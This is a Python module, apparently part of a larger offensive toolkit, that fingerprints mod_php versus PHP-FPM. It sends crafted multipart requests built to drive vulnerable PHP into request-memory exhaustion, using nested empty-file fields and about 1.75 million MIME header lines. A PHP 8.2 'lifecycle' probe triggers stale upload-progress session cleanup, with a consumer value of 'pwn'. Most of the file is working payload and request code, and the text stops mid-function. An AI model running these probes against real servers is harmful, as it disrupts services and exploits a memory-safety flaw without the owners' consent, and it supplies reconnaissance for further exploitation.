"""Conservatively fingerprint embedded mod_php versus external FastCGI.

The generic probe drives vulnerable PHP multipart startup into request-memory
exhaustion with deeply nested empty-file controls.  Equal-size controls and
fixed-length versus chunked framing expose whether PHP reads Apache's decoded
input stream directly or is bounded by FastCGI ``CONTENT_LENGTH``.  A clean,
stable no-transition can escalate to a bounded retained-MIME-header profile
for the measured 512 MiB configuration.  A narrowly calibrated same-connection
lifecycle witness handles one otherwise ambiguous PHP 8.2 configuration.

The public ``fpm`` label matches the requested validation matrix.  HTTP proves
an external FastCGI boundary; the supported target contract maps that boundary
to PHP-FPM, while arbitrary deployments could use another manager.  This
module does not inspect ordinary product headers, count workers, acquire a
memory disclosure, or resolve execution targets.
"""

from __future__ import annotations

import base64
import hashlib
import json
import secrets
import socket
import ssl
import time
import urllib.parse
import urllib.request
from dataclasses import asdict, dataclass, replace
from typing import Literal, MutableSequence


Classification = Literal["modphp", "fpm", "unknown"]

_BOUNDARY = b"P2SSAPIFP"
_MAX_RESPONSE_BYTES = 2 * 1024 * 1024
_PHP82_LIFECYCLE_BOUNDARY = b"C" * 10
_PHP82_CONSUMER_BOUNDARY = b"P2SSAPIC"
_PHP82_PRODUCER_BODY_BYTES = 1_063_052


class FingerprintError(RuntimeError):
    """The requested HTTP exchange could not be constructed safely."""


@dataclass(frozen=True)
class _PressureProfile:
    name: str
    allocation_family: Literal["nested-empty-files", "retained-mime-headers"]
    allocation_count: int
    nested_name_depth: int | None


_PRESSURE_PROFILES = (
    _PressureProfile("nested-files-128m-v1", "nested-empty-files", 900, 62),
    _PressureProfile("mime-headers-512m-v1", "retained-mime-headers", 1_750_000, None),
)


@dataclass(frozen=True)
class ExchangeObservation:
    phase: str
    request_bytes: int
    response_bytes: int
    response_body_bytes: int | None
    response_body_sha256: str | None
    http_version: str | None
    status: int | None
    content_length: int | None
    transfer_encoding: str | None
    connection: str | None
    core_memory_fatal: bool
    php82_profiled_cookie_oom: bool
    response_complete: bool
    send_error: str | None
    receive_error: str | None
    elapsed_seconds: float


@dataclass(frozen=True)
class LifecycleObservation:
    """Optional same-connection PHP 8.2 stale-session lifecycle witness."""

    profile: str
    control_consumer: ExchangeObservation
    control_postflight: ExchangeObservation
    producer: ExchangeObservation
    consumer: ExchangeObservation
    recovery: ExchangeObservation
    candidate: Classification
    reason: str


@dataclass(frozen=True)
class AttemptObservation:
    index: int
    pressure_profile: str
    control: ExchangeObservation
    pressure: ExchangeObservation
    chunked_control: ExchangeObservation
    chunked_pressure: ExchangeObservation
    lifecycle: LifecycleObservation | None
    postflight: ExchangeObservation
    candidate: Classification
    reason: str


@dataclass(frozen=True)
class DetectionReport:
    url: str
    classification: Classification
    reason: str
    transport: dict[str, object]
    topology: dict[str, object]
    baseline: ExchangeObservation
    attempts: tuple[AttemptObservation, ...]
    pressure_profiles: tuple[dict[str, object], ...]
    lifecycle_profile: dict[str, object]

    def as_dict(self) -> dict[str, object]:
        return asdict(self)

    def to_json(self, *, indent: int | None = 2) -> str:
        return json.dumps(self.as_dict(), indent=indent, sort_keys=True)


@dataclass(frozen=True)
class _Target:
    scheme: str
    host: str
    port: int
    path: str
    host_header: str
    connect_authority: str


@dataclass(frozen=True)
class _Proxy:
    host: str
    port: int
    authorization: str | None


def _target(url: str) -> _Target:
    parsed = urllib.parse.urlsplit(url)
    if parsed.scheme not in {"http", "https"}:
        raise FingerprintError("URL scheme must be http or https")
    if parsed.username is not None or parsed.password is not None:
        raise FingerprintError("target URLs containing credentials are unsupported")
    try:
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
    except ValueError as exc:
        raise FingerprintError("URL contains an invalid port") from exc
    host = parsed.hostname
    if not host:
        raise FingerprintError("URL must contain a host")
    path = urllib.parse.urlunsplit(("", "", parsed.path or "/", parsed.query, ""))
    try:
        path.encode("ascii")
    except UnicodeEncodeError as exc:
        raise FingerprintError("URL path and query must be ASCII") from exc
    bracketed = f"[{host}]" if ":" in host else host
    default_port = 443 if parsed.scheme == "https" else 80
    host_header = bracketed if port == default_port else f"{bracketed}:{port}"
    connect_authority = f"{bracketed}:{port}"
    return _Target(parsed.scheme, host, port, path, host_header, connect_authority)


def _proxy_from_url(value: str) -> _Proxy:
    parsed = urllib.parse.urlsplit(value)
    if parsed.scheme != "http":
        raise FingerprintError("only HTTP CONNECT proxies are supported")
    if not parsed.hostname:
        raise FingerprintError("proxy URL must contain a host")
    try:
        port = parsed.port or 80
    except ValueError as exc:
        raise FingerprintError("proxy URL contains an invalid port") from exc
    authorization = None
    if parsed.username is not None:
        username = urllib.parse.unquote(parsed.username)
        password = urllib.parse.unquote(parsed.password or "")
        token = base64.b64encode(f"{username}:{password}".encode()).decode("ascii")
        authorization = f"Basic {token}"
    return _Proxy(parsed.hostname, port, authorization)


def _select_proxy(target: _Target, proxy: str | None) -> _Proxy | None:
    if proxy == "":
        return None
    if proxy is not None:
        return _proxy_from_url(proxy)
    if urllib.request.proxy_bypass(target.host):
        return None
    value = urllib.request.getproxies().get(target.scheme)
    return _proxy_from_url(value) if value else None


def _read_connect_response(sock: socket.socket) -> bytes:
    data = bytearray()
    while b"\r\n\r\n" not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data.extend(chunk)
        if len(data) > 64 * 1024:
            raise FingerprintError("proxy CONNECT response headers are too large")
    return bytes(data)


def _connect(
    target: _Target,
    proxy: _Proxy | None,
    *,
    timeout: float,
    verify_tls: bool,
) -> socket.socket:
    peer = (proxy.host, proxy.port) if proxy else (target.host, target.port)
    sock = socket.create_connection(peer, timeout=timeout)
    sock.settimeout(timeout)
    if proxy:
        # CONNECT always uses URI authority-form, including the explicit port.
        # An origin-form Host header may omit a scheme's default port, but a
        # CONNECT request-target may not.
        authority = target.connect_authority
        headers = [
            f"CONNECT {authority} HTTP/1.1",
            f"Host: {authority}",
            "Proxy-Connection: keep-alive",
        ]
        if proxy.authorization:
            headers.append(f"Proxy-Authorization: {proxy.authorization}")
        sock.sendall(("\r\n".join(headers) + "\r\n\r\n").encode("ascii"))
        response = _read_connect_response(sock)
        first_line = response.split(b"\r\n", 1)[0]
        fields = first_line.split(b" ", 2)
        if len(fields) < 2 or fields[1] != b"200":
            sock.close()
            shown = first_line[:160].decode("latin-1", "replace")
            raise FingerprintError(f"proxy CONNECT failed: {shown}")
    if target.scheme == "https":
        context = ssl.create_default_context()
        if not verify_tls:
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
        sock = context.wrap_socket(sock, server_hostname=target.host)
        sock.settimeout(timeout)
    return sock


def _part(
    name: bytes,
    value: bytes = b"",
    *,
    filename: bytes | None = None,
    content_type: bytes | None = None,
) -> bytes:
    out = bytearray(b"--" + _BOUNDARY)
    out.extend(b'\r\nContent-Disposition: form-data; name="' + name + b'"')
    if filename is not None:
        out.extend(b'; filename="' + filename + b'"')
    out.extend(b"\r\n")
    if content_type is not None:
        out.extend(b"Content-Type: " + content_type + b"\r\n")
    out.extend(b"\r\n" + value + b"\r\n")
    return bytes(out)


def _pressure_body(profile: _PressureProfile) -> bytes:
    """Build one of the bounded PHP-core multipart pressure bodies."""

    if profile.allocation_family == "retained-mime-headers":
        return (
            b"--"
            + _BOUNDARY
            + b"\r\n"
            + b"X:0\r\n" * profile.allocation_count
            + b'Content-Disposition: form-data; name="pressure"\r\n\r\nx\r\n'
            + b"--"
            + _BOUNDARY
            + b"--\r\n"
        )

    out = bytearray()
    if profile.nested_name_depth is None:
        raise AssertionError("nested-file pressure requires a name depth")
    for index in range(profile.allocation_count):
        name = (f"files[R{index:05d}]" + "[a]" * profile.nested_name_depth).encode(
            "ascii"
        )
        out.extend(
            b"--"
            + _BOUNDARY
            + b'\r\nContent-Disposition: form-data; name="'
            + name
            + b'"; filename=""\r\n'
            + b"Content-Type: application/octet-stream\r\n\r\n\r\n"
        )
    out.extend(b"--" + _BOUNDARY + b"--\r\n")
    return bytes(out)


def _control_body(sid: bytes, target_size: int) -> bytes:
    prefix = _part(b"PHPSESSID", sid) + _part(
        b"PHP_SESSION_UPLOAD_PROGRESS", b"control"
    )
    file_head = (
        b"--"
        + _BOUNDARY
        + b'\r\nContent-Disposition: form-data; name="sapi_fp"; filename="probe.bin"\r\n'
        + b"Content-Type: application/octet-stream\r\n\r\n"
    )
    suffix = b"\r\n--" + _BOUNDARY + b"--\r\n"
    padding = target_size - len(prefix) - len(file_head) - len(suffix)
    if padding < 0:
        raise AssertionError("pressure request is smaller than its control framing")
    return prefix + file_head + b"C" * padding + suffix


def _multipart_part(
    boundary: bytes,
    name: bytes,
    value: bytes,
    *,
    filename: bytes | None = None,
    content_type: bytes | None = None,
) -> bytes:
    """Render the small exact multipart subset used by the lifecycle probe."""

    out = bytearray(b"--" + boundary + b"\r\n")
    out.extend(b'Content-Disposition: form-data; name="' + name + b'"')
    if filename is not None:
        out.extend(b'; filename="' + filename + b'"')
        out.extend(
            b"\r\nContent-Type: " + (content_type or b"application/octet-stream")
        )
    out.extend(b"\r\n\r\n" + value + b"\r\n")
    return bytes(out)


def _php82_lifecycle_producer_body() -> bytes:
    """Return the PHP 8.2/128 MiB core send-cookie OOM producer."""

    out = bytearray()
    for index in range(859):
        name = (f"files[R{index:05d}{'K' * 90}]" + "[a]" * 62).encode("ascii")
        if index == 0:
            filename, content_type = b"A", b"C" * 103
        elif index == 1:
            filename, content_type = b"A", b"C" * 231
        else:
            filename, content_type = b"", b"application/octet-stream"
        out.extend(
            _multipart_part(
                _PHP82_LIFECYCLE_BOUNDARY,
                name,
                b"",
                filename=filename,
                content_type=content_type,
            )
        )
    for index in range(14):
        name = f"f{index:04d}".ljust(103, "x").encode("ascii")
        out.extend(_multipart_part(_PHP82_LIFECYCLE_BOUNDARY, name, b"v" * 8))
    for index in range(78):
        out.extend(
            _multipart_part(
                _PHP82_LIFECYCLE_BOUNDARY,
                f"b{index:04d}".encode("ascii"),
                b"B" * 8000,
            )
        )
    for index in range(20):
        name = f"u{index:02d}"
        if index < 5:
            name = name.ljust(231, "u")
        out.extend(
            _multipart_part(
                _PHP82_LIFECYCLE_BOUNDARY,
                name.encode("ascii"),
                b"U" * 4000,
            )
        )
    out.extend(_multipart_part(_PHP82_LIFECYCLE_BOUNDARY, b"PHPSESSID", b"\x00"))
    out.extend(
        _multipart_part(
            _PHP82_LIFECYCLE_BOUNDARY,
            b"PHP_SESSION_UPLOAD_PROGRESS",
            b"k" * 4000,
        )
    )
    out.extend(
        _multipart_part(
            _PHP82_LIFECYCLE_BOUNDARY,
            b"F" * 103,
            b"A" * 64,
            filename=b"A" * 99 + b".txt",
            content_type=b"application/octet-stream",
        )
    )
    out.extend(b"--" + _PHP82_LIFECYCLE_BOUNDARY + b"--\r\n")
    body = bytes(out)
    if len(body) != _PHP82_PRODUCER_BODY_BYTES:
        raise AssertionError("PHP 8.2 lifecycle producer geometry drifted")
    return body


def _php82_lifecycle_consumer_body() -> bytes:
    """Trigger stale upload-progress cleanup without returning memory bytes."""

    return (
        _multipart_part(_PHP82_CONSUMER_BOUNDARY, b"PHPSESSID", b"a")
        + _multipart_part(
            _PHP82_CONSUMER_BOUNDARY,
            b"PHP_SESSION_UPLOAD_PROGRESS",
            b"pwn",
        )
        + b"--"
        + _PHP82_CONSUMER_BOUNDARY
        + b"--\r\n"
    )


def _append_query(path: str, fields: tuple[tuple[str, str], ...]) -> str:
    encoded = urllib.parse.urlencode(fields, encoding="ascii", errors="strict")
    return path + ("&" if "?" in path else "?") + encoded


def _request(target: _Target, method: str, body: bytes | None = None) -> bytes:
    head = bytearray(
        f"{method} {target.path} HTTP/1.1\r\nHost: {target.host_header}\r\n"
        "User-Agent: php-sapi-fingerprint/1\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n".encode("ascii")
    )
    if body is not None:
        head.extend(
            b"Content-Type: multipart/form-data; boundary=" + _BOUNDARY + b"\r\n"
        )
        head.extend(f"Content-Length: {len(body)}\r\n".encode("ascii"))
    head.extend(b"\r\n")
    if body is not None:
        head.extend(body)
    return bytes(head)


def _chunked_request(target: _Target, body: bytes) -> bytes:
    """Render one HTTP/1.1 chunked POST without a Content-Length field."""

    head = bytearray(
        f"POST {target.path} HTTP/1.1\r\nHost: {target.host_header}\r\n"
        "User-Agent: php-sapi-fingerprint/1\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n".encode("ascii")
    )
    head.extend(b"Content-Type: multipart/form-data; boundary=" + _BOUNDARY + b"\r\n")
    head.extend(b"Transfer-Encoding: chunked\r\n\r\n")
    for start in range(0, len(body), 64 * 1024):
        chunk = body[start : start + 64 * 1024]
        head.extend(f"{len(chunk):x}\r\n".encode("ascii"))
        head.extend(chunk)
        head.extend(b"\r\n")
    head.extend(b"0\r\n\r\n")
    return bytes(head)


def _keepalive_chunked_request(
    target: _Target,
    body: bytes,
    boundary: bytes,
    *,
    path: str | None = None,
    headers: tuple[tuple[bytes, bytes], ...] = (),
    close: bool = False,
) -> bytes:
    """Render one framed request for a caller-owned persistent connection."""

    request_path = target.path if path is None else path
    head = bytearray(
        f"POST {request_path} HTTP/1.1\r\nHost: {target.host_header}\r\n"
        "User-Agent: php-sapi-fingerprint/1\r\n"
        "Accept: */*\r\n".encode("ascii")
    )
    head.extend(b"Content-Type: multipart/form-data; boundary=" + boundary + b"\r\n")
    head.extend(b"Transfer-Encoding: chunked\r\n")
    head.extend(b"Connection: close\r\n" if close else b"Connection: keep-alive\r\n")
    for name, value in headers:
        if (
            not name
            or any(byte <= 0x20 or byte >= 0x7F or byte == 0x3A for byte in name)
            or any(byte < 0x20 or byte > 0x7E for byte in value)
        ):
            raise FingerprintError("lifecycle request headers must be visible ASCII")
        head.extend(name + b": " + value + b"\r\n")
    head.extend(b"\r\n")
    for start in range(0, len(body), 64 * 1024):
        chunk = body[start : start + 64 * 1024]
        head.extend(f"{len(chunk):x}\r\n".encode("ascii"))
        head.extend(chunk)
        head.extend(b"\r\n")
    head.extend(b"0\r\n\r\n")
    return bytes(head)


def _keepalive_get_request(target: _Target, *, close: bool) -> bytes:
    connection = "close" if close else "keep-alive"
    return (
        f"GET {target.path} HTTP/1.1\r\nHost: {target.host_header}\r\n"
        "User-Agent: php-sapi-fingerprint/1\r\n"
        f"Connection: {connection}\r\n\r\n"
    ).encode("ascii")


def _clean_error(exc: BaseException) -> str:
    message = str(exc).replace("\r", " ").replace("\n", " ")
    return f"{type(exc).__name__}: {message[:240]}"


def _parse_response(
    raw: bytes,
) -> tuple[
    str | None, int | None, int | None, str | None, str | None, int | None, bytes
]:
    if not raw:
        return None, None, None, None, None, None, b""
    header_end = raw.find(b"\r\n\r\n")
    if header_end < 0:
        return None, None, None, None, None, None, b""
    lines = raw[:header_end].split(b"\r\n")
    status_line = lines[0].split(b" ", 2)
    if len(status_line) < 2 or not status_line[0].startswith(b"HTTP/"):
        return None, None, None, None, None, None, raw[header_end + 4 :]
    try:
        status = int(status_line[1])
    except ValueError:
        status = None
    headers: dict[bytes, bytes] = {}
    for line in lines[1:]:
        if b":" not in line:
            continue
        name, value = line.split(b":", 1)
        headers[name.strip().lower()] = value.strip()
    length = None
    if b"content-length" in headers:
        try:
            length = int(headers[b"content-length"])
        except ValueError:
            pass
    body = raw[header_end + 4 :]
    return (
        status_line[0].decode("ascii", "replace"),
        status,
        length,
        headers.get(b"transfer-encoding", b"").decode("latin-1") or None,
        headers.get(b"connection", b"").decode("latin-1") or None,
        header_end + 4,
        body,
    )


def _response_observation(
    raw: bytes,
    request_bytes: int,
    phase: str,
    start: float,
    *,
    send_error: str | None,
    receive_error: str | None,
    framed_complete: bool | None = None,
) -> ExchangeObservation:
    version, status, length, transfer, connection, header_bytes, body = _parse_response(
        raw
    )
    complete = False
    if framed_complete is not None:
        complete = framed_complete
    elif header_bytes is not None:
        if length is not None:
            complete = len(body) >= length
        elif (connection or "").lower() == "close" and receive_error is None:
            complete = True
        elif receive_error is None:
            complete = True
    body_length = len(body) if header_bytes is not None else None
    body_sha = hashlib.sha256(body).hexdigest() if header_bytes is not None else None
    lowered_body = body.lower()
    core_memory_fatal = (
        b"allowed memory size of" in lowered_body
        and b"exhausted" in lowered_body
        and b"unknown" in lowered_body
    )
    php82_profiled_cookie_oom = (
        b"allowed memory size of 134217728 bytes exhausted" in lowered_body
        and b"tried to allocate 4096 bytes" in lowered_body
        and b"unknown" in lowered_body
    )
    return ExchangeObservation(
        phase=phase,
        request_bytes=request_bytes,
        response_bytes=len(raw),
        response_body_bytes=body_length,
        response_body_sha256=body_sha,
        http_version=version,
        status=status,
        content_length=length,
        transfer_encoding=transfer,
        connection=connection,
        core_memory_fatal=core_memory_fatal,
        php82_profiled_cookie_oom=php82_profiled_cookie_oom,
        response_complete=complete,
        send_error=send_error,
        receive_error=receive_error,
        elapsed_seconds=round(time.monotonic() - start, 6),
    )


def _receive_framed_response(
    sock: socket.socket,
) -> tuple[bytes, bool, bool, str | None]:
    """Read exactly one HTTP/1.x response without consuming a later response."""

    data = bytearray()

    def receive(required: int | None = None) -> bool:
        while required is None or len(data) < required:
            if len(data) >= _MAX_RESPONSE_BYTES:
                return False
            try:
                block = sock.recv(min(64 * 1024, _MAX_RESPONSE_BYTES - len(data)))
            except OSError as exc:
                raise FingerprintError(_clean_error(exc)) from exc
            if not block:
                return False
            data.extend(block)
            if required is None:
                return True
        return True

    try:
        while b"\r\n\r\n" not in data:
            if not receive():
                message = (
                    "connection closed before HTTP response"
                    if not data
                    else "connection closed within HTTP response headers"
                )
                return bytes(data), False, True, message
        header_end = data.index(b"\r\n\r\n") + 4
        version, status, length, transfer, connection, _, _ = _parse_response(
            bytes(data[:header_end])
        )
        if version is None or status is None:
            return bytes(data), False, True, "malformed HTTP response headers"
        tokens = {
            token.strip().lower()
            for token in (connection or "").split(",")
            if token.strip()
        }
        will_close = "close" in tokens or (
            version == "HTTP/1.0" and "keep-alive" not in tokens
        )
        bodyless = 100 <= status < 200 or status in {204, 304}
        if bodyless:
            return bytes(data[:header_end]), True, will_close, None
        if length is not None:
            end = header_end + length
            if end > _MAX_RESPONSE_BYTES:
                return bytes(data), False, will_close, "HTTP response exceeds cap"
            if not receive(end):
                return bytes(data), False, True, "connection closed within HTTP body"
            return bytes(data[:end]), True, will_close, None
        if transfer and transfer.lower().split(",")[-1].strip() == "chunked":
            cursor = header_end
            while True:
                while b"\r\n" not in data[cursor:]:
                    if not receive():
                        return (
                            bytes(data),
                            False,
                            True,
                            "connection closed within response chunk size",
                        )
                line_end = data.index(b"\r\n", cursor)
                size_field = bytes(data[cursor:line_end]).split(b";", 1)[0].strip()
                try:
                    size = int(size_field, 16)
                except ValueError:
                    return bytes(data), False, will_close, "invalid response chunk size"
                cursor = line_end + 2
                if size == 0:
                    while True:
                        trailer_start = cursor
                        while b"\r\n" not in data[cursor:]:
                            if not receive():
                                return (
                                    bytes(data),
                                    False,
                                    True,
                                    "connection closed within response trailers",
                                )
                        trailer_end = data.index(b"\r\n", cursor)
                        cursor = trailer_end + 2
                        if trailer_end == trailer_start:
                            return bytes(data[:cursor]), True, will_close, None
                end = cursor + size + 2
                if end > _MAX_RESPONSE_BYTES:
                    return bytes(data), False, will_close, "HTTP response exceeds cap"
                if not receive(end):
                    return (
                        bytes(data),
                        False,
                        True,
                        "connection closed within response chunk",
                    )
                if data[cursor + size : end] != b"\r\n":
                    return bytes(data), False, will_close, "malformed response chunk"
                cursor = end
        if not will_close:
            return bytes(data), False, False, "keep-alive response has no body framing"
        while receive():
            pass
        return bytes(data), True, True, None
    except FingerprintError as exc:
        return bytes(data), False, True, str(exc)


def _persistent_exchange(
    sock: socket.socket,
    request: bytes,
    phase: str,
) -> tuple[ExchangeObservation, bool]:
    start = time.monotonic()
    try:
        sock.sendall(request)
    except OSError as exc:
        error = _clean_error(exc)
        return (
            _response_observation(
                b"",
                len(request),
                phase,
                start,
                send_error=error,
                receive_error=None,
                framed_complete=False,
            ),
            True,
        )
    raw, complete, will_close, receive_error = _receive_framed_response(sock)
    return (
        _response_observation(
            raw,
            len(request),
            phase,
            start,
            send_error=None,
            receive_error=receive_error,
            framed_complete=complete,
        ),
        will_close,
    )


def _exchange(
    target: _Target,
    proxy: _Proxy | None,
    request: bytes,
    phase: str,
    *,
    timeout: float,
    verify_tls: bool,
) -> ExchangeObservation:
    start = time.monotonic()
    raw = bytearray()
    send_error = None
    receive_error = None
    sock: socket.socket | None = None
    try:
        sock = _connect(target, proxy, timeout=timeout, verify_tls=verify_tls)
        try:
            sock.sendall(request)
        except OSError as exc:
            send_error = _clean_error(exc)
        try:
            while len(raw) < _MAX_RESPONSE_BYTES:
                chunk = sock.recv(min(64 * 1024, _MAX_RESPONSE_BYTES - len(raw)))
                if not chunk:
                    break
                raw.extend(chunk)
        except OSError as exc:
            receive_error = _clean_error(exc)
    except (OSError, ssl.SSLError, FingerprintError) as exc:
        receive_error = _clean_error(exc)
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
    return _response_observation(
        bytes(raw),
        len(request),
        phase,
        start,
        send_error=send_error,
        receive_error=receive_error,
    )


def _healthy_like(
    baseline: ExchangeObservation, postflight: ExchangeObservation
) -> bool:
    return (
        baseline.status is not None
        and baseline.status < 500
        and postflight.status is not None
        and postflight.status < 500
        and baseline.status == postflight.status
    )


def _pressure_transition(
    control: ExchangeObservation, pressure: ExchangeObservation
) -> bool:
    if (
        control.status is None
        or pressure.status is None
        or not control.response_complete
        or not pressure.response_complete
    ):
        return False
    if (
        pressure.status == control.status
        and pressure.response_body_sha256 == control.response_body_sha256
    ):
        return False
    if pressure.core_memory_fatal and not control.core_memory_fatal:
        return True
    if pressure.status == 500 and pressure.http_version == "HTTP/1.0":
        return True
    if pressure.status in {502, 503, 504} and control.status not in {502, 503, 504}:
        return True
    if pressure.status == 500 and control.status < 500:
        return True
    return bool(
        pressure.status < 500
        and control.status < 500
        and pressure.response_body_bytes == 0
        and (
            control.status != pressure.status
            or control.response_body_bytes not in {None, 0}
        )
    )


def _similar_application_response(
    control: ExchangeObservation, pressure: ExchangeObservation
) -> bool:
    if (
        control.status is None
        or pressure.status is None
        or control.status >= 500
        or pressure.status != control.status
        or not control.response_complete
        or not pressure.response_complete
        or control.response_body_bytes is None
        or pressure.response_body_bytes is None
    ):
        return False
    if control.response_body_sha256 == pressure.response_body_sha256:
        return True
    larger = max(control.response_body_bytes, pressure.response_body_bytes)
    delta = abs(control.response_body_bytes - pressure.response_body_bytes)
    return larger > 0 and delta <= max(4096, larger // 10)


def _equivalent_complete_response(
    left: ExchangeObservation, right: ExchangeObservation
) -> bool:
    """Compare a paired framing control even when the frontend returns 5xx."""

    return bool(
        left.status is not None
        and left.status == right.status
        and left.response_complete
        and right.response_complete
        and left.response_body_sha256 == right.response_body_sha256
    )


def _frontend_gateway_response(response: ExchangeObservation) -> bool:
    return bool(
        response.status in {502, 503, 504}
        and response.response_complete
        and not response.core_memory_fatal
    )


def _chunked_ordinary_response(
    baseline: ExchangeObservation,
    fixed_control: ExchangeObservation,
    response: ExchangeObservation,
) -> bool:
    """Recognize an ordinary response despite the ignored chunked body."""

    return _similar_application_response(baseline, response) or (
        _similar_application_response(fixed_control, response)
    )


def _candidate(
    baseline: ExchangeObservation,
    control: ExchangeObservation,
    pressure: ExchangeObservation,
    chunked_control: ExchangeObservation,
    chunked_pressure: ExchangeObservation,
    postflight: ExchangeObservation,
) -> tuple[Classification, str]:
    if not _healthy_like(baseline, postflight):
        return "unknown", "postflight did not match the healthy baseline"
    if control.status is None or not control.response_complete:
        return "unknown", "wire-size control did not produce a complete HTTP response"
    if pressure.status is None or not pressure.response_complete:
        return "unknown", "pressure request did not produce a complete HTTP response"
    if chunked_control.status is None or not chunked_control.response_complete:
        return "unknown", "chunked control did not produce a complete HTTP response"
    if chunked_pressure.status is None or not chunked_pressure.response_complete:
        return "unknown", "chunked pressure did not produce a complete HTTP response"
    if (
        pressure.status == control.status
        and pressure.response_body_sha256 == control.response_body_sha256
    ):
        return "unknown", "pressure response was identical to the non-OOM control"
    fixed_transition = _pressure_transition(control, pressure)
    chunked_transition = _pressure_transition(chunked_control, chunked_pressure)
    framing_diverged = (
        pressure.status != chunked_pressure.status
        or pressure.response_body_sha256 != chunked_pressure.response_body_sha256
    )
    if pressure.status == 500 and pressure.http_version == "HTTP/1.0":
        return "modphp", "startup OOM returned an in-process HTTP 500"
    if (
        fixed_transition
        and framing_diverged
        and (
            (
                (
                    _chunked_ordinary_response(baseline, control, chunked_control)
                    or _frontend_gateway_response(chunked_control)
                )
                and _chunked_ordinary_response(baseline, control, chunked_pressure)
            )
            or (
                not chunked_transition
                and _equivalent_complete_response(chunked_control, chunked_pressure)
            )
        )
    ):
        return (
            "fpm",
            "fixed-length pressure reached PHP, but the large chunked body was "
            "not exposed through the default FastCGI CONTENT_LENGTH contract",
        )
    if fixed_transition and chunked_transition:
        return (
            "unknown",
            "both fixed-length and chunked bodies reached PHP; this is consistent "
            "with mod_php but also with a FastCGI frontend that synthesizes "
            "CONTENT_LENGTH",
        )
    if pressure.core_memory_fatal and not control.core_memory_fatal:
        return (
            "unknown",
            "startup fatal output is ambiguous across mod_php and FPM when "
            "PHP displays startup errors",
        )
    return "unknown", "response did not match a proven startup-failure signature"


def _normalize_chunked_gateway_race(
    baseline: ExchangeObservation,
    attempts: list[AttemptObservation],
) -> list[AttemptObservation]:
    """Use paired retries to prove a pressure-side 503 is not pressure-specific."""

    if len(attempts) < 2 or any(item.candidate == "modphp" for item in attempts):
        return attempts
    observations = [
        response
        for attempt in attempts
        for response in (attempt.chunked_control, attempt.chunked_pressure)
    ]
    if any(
        response.core_memory_fatal
        or not response.response_complete
        or response.status is None
        for response in observations
    ):
        return attempts
    if not all(
        _chunked_ordinary_response(baseline, attempt.control, response)
        or _frontend_gateway_response(response)
        for attempt in attempts
        for response in (attempt.chunked_control, attempt.chunked_pressure)
    ):
        return attempts
    if not (
        any(_frontend_gateway_response(item.chunked_control) for item in attempts)
        and any(_frontend_gateway_response(item.chunked_pressure) for item in attempts)
        and any(
            _chunked_ordinary_response(baseline, item.control, item.chunked_control)
            for item in attempts
        )
        and any(
            _chunked_ordinary_response(baseline, item.control, item.chunked_pressure)
            for item in attempts
        )
    ):
        return attempts
    if not all(_pressure_transition(item.control, item.pressure) for item in attempts):
        return attempts
    reason = (
        "paired retries put the same complete FastCGI gateway response on both "
        "the chunked control and pressure while fixed-length pressure remained "
        "stable; this is the Apache request-forwarding race, not a PHP-body "
        "transition"
    )
    return [
        replace(item, candidate="fpm", reason=reason)
        if item.candidate == "unknown"
        else item
        for item in attempts
    ]


def _missing_exchange(phase: str, message: str) -> ExchangeObservation:
    start = time.monotonic()
    return _response_observation(
        b"",
        0,
        phase,
        start,
        send_error=None,
        receive_error=message,
        framed_complete=False,
    )


def _php82_lifecycle_probe(
    target: _Target,
    proxy: _Proxy | None,
    baseline: ExchangeObservation,
    *,
    timeout: float,
    verify_tls: bool,
) -> LifecycleObservation:
    """Test whether startup-failure state survives in the HTTP handler process."""

    consumer_body = _php82_lifecycle_consumer_body()
    consumer_request = _keepalive_chunked_request(
        target,
        consumer_body,
        _PHP82_CONSUMER_BOUNDARY,
    )
    control_consumer = _missing_exchange(
        "lifecycle-control-consumer", "control connection was not opened"
    )
    control_postflight = _missing_exchange(
        "lifecycle-control-postflight", "control connection was not reusable"
    )
    control_sock: socket.socket | None = None
    try:
        control_sock = _connect(target, proxy, timeout=timeout, verify_tls=verify_tls)
        control_consumer, control_closed = _persistent_exchange(
            control_sock,
            consumer_request,
            "lifecycle-control-consumer",
        )
        if not control_closed:
            control_postflight, _ = _persistent_exchange(
                control_sock,
                _keepalive_get_request(target, close=True),
                "lifecycle-control-postflight",
            )
    except (OSError, ssl.SSLError, FingerprintError) as exc:
        control_postflight = _missing_exchange(
            "lifecycle-control-postflight", _clean_error(exc)
        )
    finally:
        if control_sock is not None:
            try:
                control_sock.close()
            except OSError:
                pass

    producer_body = _php82_lifecycle_producer_body()
    producer_path = _append_query(
        target.path,
        tuple((f"q{index:07d}", "v") for index in range(5)),
    )
    producer_request = _keepalive_chunked_request(
        target,
        producer_body,
        _PHP82_LIFECYCLE_BOUNDARY,
        path=producer_path,
        headers=((b"Cookie", b"c000".ljust(32, b"c") + b"=v"),),
    )
    producer = _missing_exchange(
        "lifecycle-producer", "producer connection was not opened"
    )
    consumer = _missing_exchange(
        "lifecycle-consumer", "producer connection was not reusable"
    )
    probe_sock: socket.socket | None = None
    try:
        probe_sock = _connect(target, proxy, timeout=timeout, verify_tls=verify_tls)
        producer, producer_closed = _persistent_exchange(
            probe_sock,
            producer_request,
            "lifecycle-producer",
        )
        if not producer_closed:
            consumer, _ = _persistent_exchange(
                probe_sock,
                consumer_request,
                "lifecycle-consumer",
            )
    except (OSError, ssl.SSLError, FingerprintError) as exc:
        consumer = _missing_exchange("lifecycle-consumer", _clean_error(exc))
    finally:
        if probe_sock is not None:
            try:
                probe_sock.close()
            except OSError:
                pass

    recovery = _exchange(
        target,
        proxy,
        _request(target, "GET"),
        "lifecycle-recovery",
        timeout=timeout,
        verify_tls=verify_tls,
    )
    control_ok = (
        control_consumer.status is not None
        and control_consumer.status < 500
        and control_consumer.response_complete
        and _healthy_like(baseline, control_postflight)
    )
    exact_close = (
        consumer.status is None
        and consumer.response_bytes == 0
        and not consumer.response_complete
        and consumer.send_error is None
        and consumer.receive_error == "connection closed before HTTP response"
    )
    if (
        control_ok
        and producer.status is not None
        and producer.status < 500
        and producer.response_complete
        and producer.php82_profiled_cookie_oom
        and exact_close
        and _healthy_like(baseline, recovery)
    ):
        candidate: Classification = "modphp"
        reason = (
            "the PHP 8.2 startup OOM preserved stale PHP session state in the "
            "same HTTP handler process; the bounded cleanup witness then closed "
            "that connection while the frontend recovered"
        )
